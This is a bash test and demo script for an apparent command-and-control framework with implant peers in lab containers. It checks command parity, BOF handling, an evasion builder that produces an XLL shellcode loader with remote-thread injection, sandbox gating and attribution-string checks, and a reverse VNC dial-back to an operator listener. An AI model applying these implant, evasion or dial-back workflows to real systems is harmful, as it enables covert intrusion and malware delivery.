    # command the Rust core CARRIES answers the way a Go rascal answers it. A
    # stage that samples six of twenty-two is a weaker claim wearing the same
    # name, and the two divergences this sweep found on its first run were both
    # in commands the six never touched:
    #
    #   `ls` MODE column   go Lrwxrwxrwx / dtrwxrwxrwx   rust -rwxrwxrwx / drwxrwxrwx
    #   a failed command   go `error: <text>`            rust `<text>`
    #
    # The first made a symlink read as a regular file and /tmp read as a plain
    # world-writable directory; the second made nine `HasPrefix(resp, "error:")`
    # branches in the controller read a Rust peer's FAILURES as DATA. Both are
    # fixed and both are pinned by cross-language vectors now; the sweep stays
    # because it is the only check that drives the two implementations side by
    # side on one mesh.
    #
    # TWO SESSIONS, ONE PER PEER, AND NOT ONE SESSION WITH TWO HALVES.
    # MEASURED while building this: `download` and `upload` reply
    # ASYNCHRONOUSLY, and in a single session the Rust peer's "Download
    # complete: 173 bytes" landed inside the GO peer's half of the transcript.
    # Attribution by position cannot survive that; a separate session per peer
    # can.
    #
    # `kill` AND `purge` ARE EXCLUDED BY NAME, with the reason: they end the
    # process, and `purge` deletes the running image. Driving them would end
    # both peers mid-stage. Named rather than filtered by tier, so a third
    # command cannot join the exclusion by accident.
    local cmds parity_rust parity_go
    cmds="$(cat <<'RDCMDS'
download /etc/hosts /tmp/rd-dl-probe
upload /etc/hosts /tmp/rd-up-probe
pwd
cd /tmp
pwd
ls /
ls /etc
lsjson /etc
mkdir /tmp/rd-parity
hash /etc/hosts
peek /etc/hosts 64
env
ps
info
run echo rd-parity-probe
scan 127.0.0.1 22
gatekeeper /etc/hosts
persist probe
retime
reident
morph
tunnel status
RDCMDS
)"
    _parity_drive() { # <peer> -> prints the transcript
        "$DOCKER" exec -i -e MESH_PSK="$psk" "$c" sh -c 'controller --audit "" 2>&1' <<PEOF 2>&1 || true
sign -path /op.key
use $1
${cmds}
exit
PEOF
    }
    parity_rust="$(_parity_drive "$rustpeer" | sed 's/\x1b\[[0-9;]*m//g')"
    parity_go="$(_parity_drive "$fullpeer" | sed 's/\x1b\[[0-9;]*m//g')"
    printf '%s' "$parity_rust" > /tmp/rd-rust-parity-rust.log
    printf '%s' "$parity_go"   > /tmp/rd-rust-parity-go.log

    echo -e "  ${C_GRAY}    the carried surface, command by command, against the Go peer:${C_RESET}"
    _pchk() { # <command label> <pattern both answers must match>
        local r=0 g=0
        printf '%s' "$parity_rust" | grep -q "$2" && r=1
        printf '%s' "$parity_go"   | grep -q "$2" && g=1
        if [ "$r" = 1 ] && [ "$g" = 1 ]; then
            echo -e "    ${C_GREEN}✓${C_RESET} $1 ${C_GRAY}(both)${C_RESET}"; pass=$((pass+1))
        elif [ "$g" = 0 ]; then
            # THE GO PEER IS THE REFERENCE, so a pattern it does not satisfy is
            # a broken CHECK rather than a broken core, and it says so. A red
            # cross that blames the Rust peer for the author's bad regex is the
            # F-I4 failure in a new place.
            echo -e "    ${C_RED}✗${C_RESET} $1 ${C_GRAY}(the GO peer does not match /$2/ either — the check is wrong, not the core)${C_RESET}"
            fail=$((fail+1))
        else
            echo -e "    ${C_RED}✗${C_RESET} $1 ${C_GRAY}(go answers it, the Rust core does not: /$2/)${C_RESET}"
            fail=$((fail+1))
        fi
    }
    # ONE PATTERN PER CARRIED COMMAND, each MEASURED from both transcripts.
    #
    # `]> ` LEADS THE SINGLE-LINE ANSWERS, which the first version of these
    # patterns did not know: the controller prints its prompt and the reply on
    # ONE line, so `^/tmp$` could not match and five checks failed on the GO
    # peer too. They SAID SO — "the GO peer does not match either, the check is
    # wrong, not the core" — which is what that third answer exists for, and
    # the patterns were then taken from the committed transcripts
    # (/tmp/rd-rust-parity-{rust,go}.log) instead of from a second reading of
    # the source. Multi-line answers — `ls` rows, the scan card, `persist
    # probe` — start their own lines and are anchored as the transcript shows.
    #
    # `ls /` AS WELL AS `ls /etc`, because /etc holds no sticky directory and
    # the sticky row is one of the two shapes the MODE-column divergence turned
    # on; /etc supplies the symlink (`mtab`).
    #
    # `download` AND `upload` GO FIRST, because their replies are ASYNCHRONOUS:
    # the console prints a cmd id and the "… complete" line arrives later, out
    # of order. With them last, the session reached `exit` before the transfer
    # finished and both checks failed — on the Go peer too for `download`. The
    # nineteen commands after them are the delay.
    _pchk "pwd    — the bare path, no label"          "]> /tmp$"
    _pchk "cd     — Go's exact acknowledgement"       "Changed directory to: /tmp"
    _pchk "ls     — the three-column header"          "]> MODE  *SIZE  *NAME$"
    _pchk "ls     — a symlink's type letter (L)"      "^Lrwx"
    _pchk "ls     — a sticky directory (dt)"          "^dtrwx"
    _pchk "lsjson — the JSON field order"             '"path":"/etc","entries":\[{"name"'
    _pchk "mkdir  — the created path echoed back"     "Created directory: /tmp/rd-parity"
    _pchk "hash   — all four labelled lines"          "^SHA256: [0-9a-f]\{64\}$"
    _pchk "peek   — the bounded base64 envelope"      '"read":64,"eof":false,"b64":'
    _pchk "env    — the environment, PATH included"   "^PATH=/usr/local/sbin"
    _pchk "ps     — the process table header"         "]> PID  *USER  *TIME  *COMMAND$"
    _pchk "info   — the identifying block"            "]> OS/Arch:  *linux/"
    _pchk "run    — the child's own stdout"           "^rd-parity-probe$"
    _pchk "scan   — the result card"                  "SCAN - No alive hosts detected"
    _pchk "gatekeeper — the off-target refusal"       "off-target: reporting no result"
    _pchk "persist — probe names its platform"        "persist probe (linux)"
    _pchk "persist — and recommends a technique"      "Recommended: systemd-user"
    _pchk "retime — no beacon, said the same way"     "retime unavailable: this rascal has no HTTPS-polling beacon"
    _pchk "reident — likewise"                        "reident unavailable: this rascal has no HTTPS-polling beacon"
    _pchk "morph  — the usage line"                   "usage: morph \[verify\] <path> <signature-b64>"
    _pchk "tunnel — status, all three lines"          "^User data: not found$"
    _pchk "download — the transfer completed"         "Download complete: .* bytes transferred to /tmp/rd-dl-probe"
    _pchk "upload — the transfer completed"           "Upload complete: .* bytes transferred to /tmp/rd-up-probe"
    # THE WIRE ERROR PREFIX, which is the envelope rather than any one command's
    # text: a Go peer answers a FAILED command with `error: ` first
    # (pkg/command/handler.go), and nine places in the controller branch on it.
    # The Rust core omitted it until 2026-12-08 and its failures were read as
    # data. `retime` is the carried command that always fails on both peers, so
    # it is the one that can carry this check.
    _pchk "a failed command carries the wire \`error: \`" "error: retime unavailable"
    # AND NO CARRIED COMMAND WAS REFUSED. The sweep's whole premise: if any of
    # the twenty-two came back as a capability stub, two implementations
    # disagree about what this core is.
    if printf '%s' "$parity_rust" | grep -q "capability-unavailable"; then
        echo -e "    ${C_RED}✗${C_RESET} a CARRIED command answered with the capability stub ${C_GRAY}(see /tmp/rd-rust-parity-rust.log)${C_RESET}"
        fail=$((fail+1))
    else
        echo -e "    ${C_GREEN}✓${C_RESET} no carried command was refused"; pass=$((pass+1))
    fi
    if printf '%s' "$parity_rust" | grep -qi "unknown command"; then
        echo -e "    ${C_RED}✗${C_RESET} a CARRIED command answered 'unknown command' ${C_GRAY}(the spec's anti-goal)${C_RESET}"
        fail=$((fail+1))
    else
        echo -e "    ${C_GREEN}✓${C_RESET} no carried command said 'unknown command'"; pass=$((pass+1))
    fi

    # ── THE TIER-C BOUNDARY, OVER A WHOLE CAPABILITY GROUP ───────────────────
    #
    # VERIFIED, NOT CHANGED. The spec's non-goal is that no Tier B or C command
    # is implemented in Rust, and what makes that honest is the refusal. The
    # checks above drive ONE bof command (`bof-list`); the operator did not ask
    # for `bof-list`, they asked for BOFs — so every name in the group is
    # driven here, and each must answer with the capability refusal rather than
    # `unknown command`, which is the one answer the spec names as an anti-goal
    # because it is indistinguishable from a typo.
    #
    # `bof` IS THE GROUP THAT SHOWS BOTH HALVES on one mesh: the demo's minimal
    # Go peer KEEPS it (MIN_CAPS="core,bof") while this core cannot have it.
    local bofcmds bofout
    bofcmds="$(cat <<'RDBOF'
bof
bof-flush
bof-list
bof-preload
bof-run
busybof
getsystem
runbof
RDBOF
)"
    bofout="$("$DOCKER" exec -i -e MESH_PSK="$psk" "$c" sh -c 'controller --audit "" 2>&1' <<BEOF 2>&1 | sed 's/\x1b\[[0-9;]*m//g' || true
sign -path /op.key
use ${rustpeer}
${bofcmds}
exit
BEOF
)"
    printf '%s' "$bofout" > /tmp/rd-rust-bof-boundary.log
    echo -e "  ${C_GRAY}    the bof capability group, every command (Tier C boundary):${C_RESET}"
    local bpass=0 bfail=0 n
    # EIGHT, and the number is asserted: a group that shrank in
    # refusal-vectors.json's complete_table would make the loop below weaker
    # while leaving it green.
    n="$(printf '%s' "$bofcmds" | grep -c .)"
    if [ "$n" != "8" ]; then
        echo -e "    ${C_RED}✗${C_RESET} the bof group list has ${n} entries, expected 8"; fail=$((fail+1))
    fi
    for bc in $bofcmds; do
        # THE CONSOLE ANSWERS `bof` AND `getsystem` ITSELF (controller/repl.go
        # :666 and :1362), so those two never reach the peer and their answer
        # is the console's help card. Counted as the console's, said rather
        # than scored against the core — a tick for a reply the peer never
        # produced is the F-I4 shape.
        case "$bc" in
        bof|getsystem)
            echo -e "    ${C_GRAY}~${C_RESET} ${bc} ${C_GRAY}(the console answers this one locally; the peer is never asked)${C_RESET}"
            continue
            ;;
        esac
        if printf '%s' "$bofout" | grep -q "error: capability-unavailable: .*\"${bc}\" needs capability \"bof\""; then
            if printf '%s' "$bofout" | grep -q "\"${bc}\" needs capability \"bof\".*profile=minimal build=rustgate0001.*(--via)"; then
                echo -e "    ${C_GREEN}✓${C_RESET} ${bc} ${C_GRAY}(names bof, the profile, the build and --via)${C_RESET}"
                bpass=$((bpass+1)); pass=$((pass+1))
            else
                echo -e "    ${C_RED}✗${C_RESET} ${bc} ${C_GRAY}(refused, but without the profile, the build id or --via)${C_RESET}"
                bfail=$((bfail+1)); fail=$((fail+1))
            fi
        else
            echo -e "    ${C_RED}✗${C_RESET} ${bc} ${C_GRAY}(no honest capability refusal — see /tmp/rd-rust-bof-boundary.log)${C_RESET}"
            bfail=$((bfail+1)); fail=$((fail+1))
        fi
    done
    if printf '%s' "$bofout" | grep -qi "unknown command"; then
        echo -e "    ${C_RED}✗${C_RESET} a bof command answered 'unknown command' ${C_GRAY}(the spec's anti-goal)${C_RESET}"
        fail=$((fail+1))
    else
        echo -e "    ${C_GREEN}✓${C_RESET} not one bof command said 'unknown command'"; pass=$((pass+1))
    fi

    if [ "$fail" -eq 0 ]; then
        echo -e "  ${C_GREEN}✓${C_RESET} the Rust core answered live ${C_GRAY}(${pass}/${pass} checks, log /tmp/rd-rust-stage.log)${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} ${fail} Rust check(s) failed ${C_GRAY}— see /tmp/rd-rust-stage.log${C_RESET}"
    fi
    echo -e "  ${C_GRAY}    rust peer ${rustpeer}  ·  container fld-a-rust${C_RESET}"
    echo -e "  ${C_GRAY}    try it yourself: ${DOCKER} exec -it ${c} controller → use ${rustpeer} → info${C_RESET}"

    # `$work` IS NOT REMOVED HERE, and that is the fix rather than an omission.
    # `${work}/core` is bind-mounted as fld-a-rust's ENTRYPOINT BINARY
    # (`-v "${work}/core:/core:ro"`), and this stage deliberately leaves the
    # container running — the line above invites the operator into it. Deleting
    # the mount source under a live container leaves a peer whose binary is gone
    # from the host: the running process survives on its open inode, but the
    # container cannot be restarted and the path it was started from no longer
    # exists. The three `rm -rf "$work"` calls on the FAILURE paths above are
    # correct, because each has just removed the container.
    #
    # The directory lives under $DEMO_DIR, which the demo's own teardown removes
    # with everything else, so nothing is leaked by leaving it.
}

# ── GoWitness smoke: probe availability + self-document an operator UI ──
gowitness_smoke() {
    local port="$1" label="$2"
    command -v curl >/dev/null 2>&1 || { echo -e "  ${C_YELLOW}!${C_RESET} curl missing — skipping GoWitness smoke"; return 0; }
    local base="http://127.0.0.1:${port}"
    local info; info="$(curl -s --max-time 5 "${base}/api/recon/witness/info" 2>/dev/null || true)"
    if echo "$info" | pmatch '"available":true' 2>/dev/null; then
        echo -e "  ${C_GREEN}✓${C_RESET} GoWitness available on ${label} ${C_GRAY}(Recon ▸ Screenshots live)${C_RESET}"
        # selfDoc=true forces direct/loopback so it screenshots the operator's own UI.
        local shot; shot="$(curl -s --max-time 60 "${base}/api/recon/witness" \
            -H 'Content-Type: application/json' \
            -d "{\"targets\":[\"${base}\"],\"selfDoc\":true,\"fullPage\":false}" 2>/dev/null || true)"
        if echo "$shot" | pmatch '"shots"' 2>/dev/null && ! echo "$shot" | pmatch '"shots":\[\]' 2>/dev/null; then
            echo -e "  ${C_GREEN}✓${C_RESET} GoWitness captured a self-doc screenshot on ${label}"
        else
            echo -e "  ${C_YELLOW}!${C_RESET} GoWitness ran but returned no shot on ${label} ${C_GRAY}(chromium? see errors in the Screenshots tab)${C_RESET}"
        fi
    else
        echo -e "  ${C_YELLOW}!${C_RESET} GoWitness not available on ${label} ${C_GRAY}(gowitness/chromium missing in image — fail-honest)${C_RESET}"
    fi
}

# ── Host-side Evasion build station: real loader/sc (XLL) build + OPSEC verify ──
# This runs on the BUILD HOST (repo + nim + mingw-w64), which is where loader/sc
# actually compiles. It mirrors demos/evasion-builder/evasion-builder-demo.sh.
# reap_evasion_station kills the host-side Evasion station and echoes how many
# processes it actually signalled.
#
# TWO WAYS, BECAUSE ONE WAS NOT ENOUGH AND IT COST NINE DAYS. Measured
# 2026-12-13 on the operator's own machine: two `rascal` processes from this
# directory had been running since 2026-12-04 with `--discovery mdns`, while
# every `stop` printed "Evasion station stopped." and exited 0.
#
# The pid file is the fast path. The sweep is BELT AND BRACES, for exactly the
# reason teardown() has one: `evasion_station` used to write station.pids with
# `>` without looking at what was already in it, so an earlier run's pair became
# unfindable — nothing else on the machine recorded them — and `stop` reported
# success because the FILE existed, not because anything died.
#
# ANCHORED ON THE STATION'S OWN ABSOLUTE PATH. This host also runs long-lived
# `operator`, `rascal-1..3`, `op-alice`, `op-bob` and `smb-*` demos that are not
# this script's; a sweep on the word "rascal" would take them with it. Both
# station processes launch from "$work/" — the rascal and the controller — so
# the directory is the exact anchor, and it cannot drift the way a name list can.
#
# Every kill is guarded: under `set -e` a failed `kill` would end the script,
# and reaping a station that is already gone is the normal case, not an error.
reap_evasion_station() {
    local work="$DEMO_DIR/evasion"
    local killed=0
    local p

    if [ -f "$work/station.pids" ]; then
        for p in $(cat "$work/station.pids" 2>/dev/null || true); do
            if kill -0 "$p" 2>/dev/null; then
                if kill "$p" 2>/dev/null; then killed=$((killed + 1)); fi
            fi
        done
        /bin/rm -f "$work/station.pids"
    fi

    for p in $(pgrep -f "$work/" 2>/dev/null || true); do
        if [ "$p" = "$$" ]; then continue; fi
        if kill -0 "$p" 2>/dev/null; then
            if kill "$p" 2>/dev/null; then killed=$((killed + 1)); fi
        fi
    done

    echo "$killed"
}

evasion_station() {
    [ "$EVASION" = "1" ] || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🧪 Evasion build station (host-side, loader/sc)${C_RESET}"
    for t in curl jq; do
        command -v "$t" >/dev/null 2>&1 || { echo -e "  ${C_YELLOW}!${C_RESET} ${t} missing — skipping the Evasion build station (recipe below)"; print_evasion_recipe; return 0; }
    done
    local have_sc=1
    command -v nim >/dev/null 2>&1 || have_sc=0
    command -v x86_64-w64-mingw32-gcc >/dev/null 2>&1 || have_sc=0
    if [ "$have_sc" = 0 ]; then
        echo -e "  ${C_YELLOW}!${C_RESET} nim + mingw-w64 not both on PATH — the shellcode-loader build needs them."
        echo -e "  ${C_GRAY}      install: brew install nim mingw-w64 — then re-run, or build stageless via the UI.${C_RESET}"
        print_evasion_recipe
        return 0
    fi

    local work; work="$DEMO_DIR/evasion"; mkdir -p "$work"

    # REAP BEFORE STARTING, not just before writing the pid file. A station left
    # over from an earlier run is a second mDNS peer on this host, and the
    # moment the new pids are written the old ones are unrecoverable.
    local prior; prior="$(reap_evasion_station)"
    if [ "$prior" != "0" ]; then
        echo -e "  ${C_YELLOW}! [evasion] reaped ${prior} leftover station process(es) from an earlier run${C_RESET}"
    fi

    echo -e "  ${C_GRAY}[evasion] Building host controller + throwaway rascal...${C_RESET}"
    go build -o "$work/controller" ./controller/ || { echo -e "  ${C_YELLOW}! host controller build failed${C_RESET}"; return 0; }
    go build -o "$work/rascal" ./rascal/ || { echo -e "  ${C_YELLOW}! host rascal build failed${C_RESET}"; return 0; }

    local epsk="full-live-evasion-psk"
    # MESH_PSK is exported (not just --psk) so the rascal derives the SAME PSK-keyed
    # IPC socket the controller connects to; wait for it before launching the controller.
    MESH_PSK="$epsk" "$work/rascal" --psk "$epsk" --discovery mdns >"$work/rascal.log" 2>&1 &
    local rpid=$!
    local i
    for i in $(seq 1 20); do
        kill -0 "$rpid" 2>/dev/null || { echo -e "  ${C_YELLOW}! throwaway rascal exited early (see ${work}/rascal.log)${C_RESET}"; break; }
        grep -q "Node started" "$work/rascal.log" 2>/dev/null && break
        sleep 0.5
    done
    # Controller --graph; a held stdin keeps it alive. Scrape its loopback URL.
    #
    # THE HOLDER WAS 180 SECONDS, which meant the station the demo had just told
    # you to open was dead three minutes later — reported as "the evasion station
    # is gone" every single time. $EVASION_TTL now sets it, defaulting to a full
    # day. It is still a timeout rather than `sleep infinity` so a forgotten
    # `start` does not leave a controller running for a week.
    #
    # RD_GRAPH_PORT pins the UI port. Before this the controller always took a
    # random one and the only way to reach a stable address was a socat bridge,
    # so on a host without socat $EVASION_PORT did nothing at all and the URL
    # changed on every start.
    ( echo ""; sleep "$EVASION_TTL" ) | MESH_PSK="$epsk" RD_GRAPH_PORT="$EVASION_PORT" \
        "$work/controller" --graph >"$work/controller.log" 2>&1 &
    local cpid=$!
    local base="" i
    for i in $(seq 1 30); do
        base="$(grep -oE 'http://127\.0\.0\.1:[0-9]+' "$work/controller.log" | head -1 || true)"
        [ -n "$base" ] && break
        sleep 1
    done
    if [ -z "$base" ]; then
        echo -e "  ${C_YELLOW}! Evasion controller did not report a URL — check ${work}/controller.log${C_RESET}"
        kill "$rpid" "$cpid" >/dev/null 2>&1 || true
        return 0
    fi
    echo -e "  ${C_GREEN}✓${C_RESET} Evasion Builder UI (host): ${C_CYAN}${base}${C_RESET}  ${C_GRAY}(Tools ▾ → Evasion Builder → shellcode mode)${C_RESET}"
    # NO SOCAT BRIDGE ANY MORE. RD_GRAPH_PORT above makes the controller listen on
    # $EVASION_PORT directly, so the bridge that used to be needed — and that
    # silently did nothing on a host without socat — is gone. What is checked here
    # instead is that the port the controller actually took is the one we asked
    # for, because a mismatch means the pin failed and the printed URL is wrong.
    local gp; gp="${base##*:}"
    if [ "$gp" = "$EVASION_PORT" ]; then
        echo -e "  ${C_GREEN}✓${C_RESET} on the requested port, so the URL survives a restart: ${C_CYAN}${base}${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} asked for :${EVASION_PORT} but the controller took :${gp} — the pin did not take. ${C_GRAY}The URL above is the live one.${C_RESET}"
    fi

    # A tiny inert BYO shellcode (int3; ret) — only embedded, never executed.
    local scb64; scb64="$(printf '\xcc\xc3' | base64 | tr -d '\n')"
    local body
    body="$(jq -n --arg sc "$scb64" '{
        mode:"shellcode", goos:"windows", goarch:"amd64", strategy:"raw-host",
        format:"xll", technique:"remote_thread", shellcodeB64:$sc,
        gateMinCpus:2, procName:"C:\\Windows\\System32\\RuntimeBroker.exe"
    }')"
    echo -e "  ${C_GRAY}[evasion] POST /api/evasion/build (shellcode → XLL, remote_thread, min-cpus gate)...${C_RESET}"
    local resp job
    resp="$(curl -s --max-time 30 "${base}/api/evasion/build" -H 'Content-Type: application/json' -d "$body" || true)"
    job="$(echo "$resp" | jq -r '.job // empty' 2>/dev/null || true)"
    if [ -z "$job" ]; then
        echo -e "  ${C_YELLOW}! build did not start: ${resp}${C_RESET}"
        kill "$rpid" "$cpid" >/dev/null 2>&1 || true
        return 0
    fi
    # Drain the SSE stream until done/error (secrets like the keypair are never logged).
    ( curl -sN --max-time 600 "${base}/api/evasion/build/stream?job=${job}" || true ) | while IFS= read -r line; do
        case "$line" in
            data:*)
                local t; t="$(echo "${line#data:}" | jq -r '.type // empty' 2>/dev/null || true)"
                case "$t" in
                    stage) echo -e "  ${C_GRAY}   · $(echo "${line#data:}" | jq -r '.stage + " — " + (.state // "")' 2>/dev/null)${C_RESET}" ;;
                    done)  echo -e "  ${C_GREEN}   ✓ build done${C_RESET}" ;;
                    error) echo -e "  ${C_YELLOW}   ! $(echo "${line#data:}" | jq -r '.error // "build error"' 2>/dev/null)${C_RESET}" ;;
                esac
                ;;
        esac
    done
    local out="$work/loader.xll"
    curl -s --max-time 30 "${base}/api/evasion/build/artifact?job=${job}" -o "$out" || true
    if [ -s "$out" ]; then
        echo -e "  ${C_GREEN}✓${C_RESET} artifact: ${out} ${C_GRAY}($(wc -c <"$out" | tr -d ' ') bytes, $(file -b "$out" 2>/dev/null | cut -c1-40))${C_RESET}"
        # OPSEC strings gate (build.sh already runs its own; re-assert here).
        if strings -a "$out" 2>/dev/null | pmatch -Ei 'raccoon|benjitrapp|zigstrike|internal/sync-mesh'; then
            echo -e "  ${C_RED}   ✗ OPSEC: attribution/internal strings present in the artifact!${C_RESET}"
        else
            echo -e "  ${C_GREEN}   ✓ OPSEC strings gate clean (no raccoon/attribution/zig/internal paths)${C_RESET}"
        fi
    else
        echo -e "  ${C_YELLOW}! no artifact downloaded — check ${work}/controller.log${C_RESET}"
    fi

    echo -e "  ${C_GRAY}[evasion] Leaving the station UP so you can click through it; stopped on '$0 stop'.${C_RESET}"
    # Record the pids so `stop` can reap them.
    # Two PIDs now, not three: the socat bridge is gone with RD_GRAPH_PORT.
    printf '%s %s\n' "$rpid" "$cpid" > "$work/station.pids"
}

# intel_stage seeds the threat-intel corpus and does one refresh, through the
# controller's own REPL inside the container — not through the host-published
# port, so it works the same whether or not the operator has a tunnel up.
#
# WHY IT IS A STAGE AND NOT A DEFAULT-OFF EXTRA: a feed reader with an empty
# corpus demonstrates nothing, and the first thing anybody does with it is press
# refresh. Doing it here means the console opens with real alerts in it — at the
# honest cost of ~28 requests leaving this machine, which is why the line below
# says so before it happens.
# ── In-memory BOFs on the cgo rascal (BusyBOF + the VNC server BOF) ──
#
# Every part of this stage was once broken in a way that LOOKED like it worked.
# `busybof list` printed 64 tools while `busybof bf-cat` answered nothing at all:
# the loader stripped a leading underscore from undefined symbols (a Mach-O
# convention, meaningless on ELF), so "__errno_location" became
# "_errno_location", dlsym failed, and a double cleanup turned that error into a
# fatal SIGSEGV that killed the whole implant silently. A bind-mode VNC BOF then
# sat in an unbounded accept() holding the implant's ONLY BOF slot, so every
# later BOF hung with no output and no error.
#
# So this stage asserts OUTPUT, never acceptance. "The command was accepted" was
# true the entire time the feature did nothing.
bof_stage() {
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\xA7\xA9 In-memory BOFs (live, on the cgo rascal)${C_RESET}"
    if [ "$BOFS" != "1" ]; then
        echo -e "    ${C_GRAY}Skipped (BOFS=0).${C_RESET}"
        return 0
    fi
    if [ "$VNC_NODE" != "1" ] || [ -z "${VNC_PEER_a:-}" ]; then
        echo -e "    ${C_YELLOW}!${C_RESET} no cgo rascal in this run ${C_GRAY}(VNC_NODE=0 or no cross-compiler) \xE2\x80\x94 the ELF BOF loader needs cgo${C_RESET}"
        return 0
    fi
    local peer="$VNC_PEER_a"

    # The BOF parses its dial-back host as a dotted quad, so this is the
    # operator's container IP and not its name: the rascal resolves names over
    # DoH by default, which cannot see Docker's internal DNS.
    local opip
    # MEASURED FAILURE: fld-a-op is dual-homed since the overlay segment landed
    # (mesh A + the overlay network), and a bare range over Networks has no
    # separator -- it returned "172.23.0.210.88.7.2", the two addresses glued
    # together. The BOF was then told to dial that, and the rascal correctly
    # refused: "bad IPv4 (reverse mode needs a dotted quad)". It read as a BOF
    # failure for one stage and was an address-formatting bug all along.
    opip="$("$DOCKER" inspect fld-a-op \
        --format "{{(index .NetworkSettings.Networks \"${NET_A}\").IPAddress}}" 2>/dev/null || true)"

    # A one-shot sink for the reverse VNC. Whatever the BOF sends first is what a
    # working RFB server sends first: the "RFB 003.008" banner. socat is already
    # in the operator image for this kind of plumbing. It is deliberately
    # SHORT-LIVED: while the viewer stays connected the BOF keeps serving, and a
    # serving BOF holds the implant's only execution slot.
    if [ -n "$opip" ]; then
        "$DOCKER" exec -d fld-a-op sh -c \
            'rm -f /tmp/rd-rfb.bin; timeout 12 socat -u TCP-LISTEN:5500,reuseaddr OPEN:/tmp/rd-rfb.bin,creat,trunc' \
            >/dev/null 2>&1 || true
        sleep 1
    fi

    local hostname_on_target
    hostname_on_target="$("$DOCKER" exec fld-a-vnc sh -c 'cat /etc/hostname' 2>/dev/null | tr -d '\n' || true)"
    [ -n "$hostname_on_target" ] || hostname_on_target="fld-a-vnc"

    # Part 1: the BusyBOF tools and the reverse VNC.
    local out
    out="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
use ${peer}
busybof list
busybof bf-cat /etc/hostname
busybof bf-ls /etc | bf-grep hostname
vncbof ${VNC_OS_TOKEN} connect ${opip:-127.0.0.1} 5500
busybof bf-id
exit
EOF
)"

    local rfb=""
    [ -n "$opip" ] && rfb="$("$DOCKER" exec fld-a-op sh -c 'head -c 32 /tmp/rd-rfb.bin 2>/dev/null' 2>/dev/null || true)"
    # `TCP-LISTEN[:]5500`, NOT `TCP-LISTEN:5500` -- AND THE BRACKET IS THE WHOLE
    # POINT. `pkill -f` matches full command lines, including the command line of
    # the shell running the pkill, which carries the pattern as a literal.
    # MEASURED in an alpine container, which is what these `docker exec`s run in:
    # with the plain spelling the shell killed ITSELF and the statement after the
    # pkill was never reached; with the bracket it was. GNU/BusyBox pkill does not
    # exclude its ancestors -- BSD pkill does, which is why this never showed on
    # the development host. Same fix as scripts/test/run-windows-tests.sh's
    # `http[.]server`, which this branch made the same day and did not carry here.
    "$DOCKER" exec fld-a-op sh -c 'pkill -f "TCP-LISTEN[:]5500" || true' >/dev/null 2>&1 || true

    # Part 2: the execution slot, measured deterministically.
    #
    # A bind-mode VNC BOF with nobody to connect holds the slot for exactly as
    # long as we tell it to, which makes it the right instrument here — the
    # reverse-connect session above ends whenever the viewer does, so using THAT
    # to prove contention would be a race. Two overlapping operator sessions: one
    # parks the slot, the other asks for it a moment later and must be refused BY
    # NAME within seconds. Before the slot existed it blocked forever instead: the
    # rascal logged "Executing: …" and never answered again.
    sleep 4
    local park="/tmp/rd-bof-park.log"
    ( "$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF
sign -path /op.key
use ${peer}
vncbof ${VNC_OS_TOKEN} bind 127.0.0.1 5901 20
exit
EOF
) >"$park" 2>&1 &
    local parkpid=$!
    sleep 5
    local out2
    out2="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
use ${peer}
busybof bf-id
exit
EOF
)"
    # The parking session stays open long enough to receive the BOF's own
    # give-up message (vncbof waits up to 30s for a reply, the BOF gives up at 20).
    wait "$parkpid" 2>/dev/null || true
    local out3
    out3="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
use ${peer}
busybof bf-uname
exit
EOF
)"
    out="$(printf '%s\n%s\n%s\n%s' "$out" "$(cat "$park" 2>/dev/null || true)" "$out2" "$out3" \
           | sed 's/\x1b\[[0-9;]*m//g')"
    printf '%s' "$out" > /tmp/rd-bof-stage.log

    local pass=0 fail=0
    _bchk() { # <label> <grep-pattern>   (prefix the pattern with ! to assert ABSENCE)
        local pat="$2" want_absent=0
        case "$pat" in !*) pat="${pat#!}"; want_absent=1 ;; esac
        if [ "$want_absent" = 1 ]; then
            if printf '%s' "$out" | pmatch -i "$pat"; then
                echo -e "    ${C_RED}\xE2\x9C\x97${C_RESET} $1 ${C_GRAY}(must NOT contain /$pat/)${C_RESET}"; fail=$((fail+1))
            else
                echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} $1"; pass=$((pass+1))
            fi
            return
        fi
        if printf '%s' "$out" | pmatch -i "$pat"; then
            echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} $1"; pass=$((pass+1))
        else
            echo -e "    ${C_RED}\xE2\x9C\x97${C_RESET} $1 ${C_GRAY}(expected /$pat/)${C_RESET}"; fail=$((fail+1))
        fi
    }

    _bchk "the loader is present (not a CGO_ENABLED=0 build)" "!no in-memory ELF loader"
    _bchk "busybof list enumerates the embedded tools"        "BusyBOF Tools ([0-9]* available"
    # THE regression: before the symbol fix this produced nothing whatsoever.
    _bchk "bf-cat returns the target's real hostname"         "$hostname_on_target"
    _bchk "a BOF-to-BOF pipe chain carries data"              "hostname"
    _bchk "no tool failed on an unresolvable libc symbol"     "!unresolved symbol"
    # A BOF sent while a long-lived one holds the slot is refused by name within
    # seconds. Before the slot existed it blocked forever instead: the rascal
    # logged "Executing: …" and never answered again.
    _bchk "a BOF sent while another holds the slot is refused, not hung" "another BOF is still running"
    _bchk "the refusal says WHY one BOF at a time"             "Beacon output buffer is process-global"
    # Bind mode must end by itself and give the slot back.
    _bchk "bind mode gives the slot back instead of parking"  "no viewer connected within"
    # And the proof that it really did: a BOF AFTER the long-lived one, for real.
    _bchk "a BOF still runs after the long-lived one ended"   "Linux"

    if printf '%s' "$rfb" | pmatch "RFB 003"; then
        echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} the VNC BOF dialled back and spoke RFB ${C_GRAY}($(printf '%s' "$rfb" | tr -dc '[:print:]' | head -c 12))${C_RESET}"
        pass=$((pass+1))
    elif [ -z "$opip" ]; then
        echo -e "    ${C_YELLOW}!${C_RESET} no operator IP \xE2\x80\x94 skipped the reverse-VNC capture"
    else
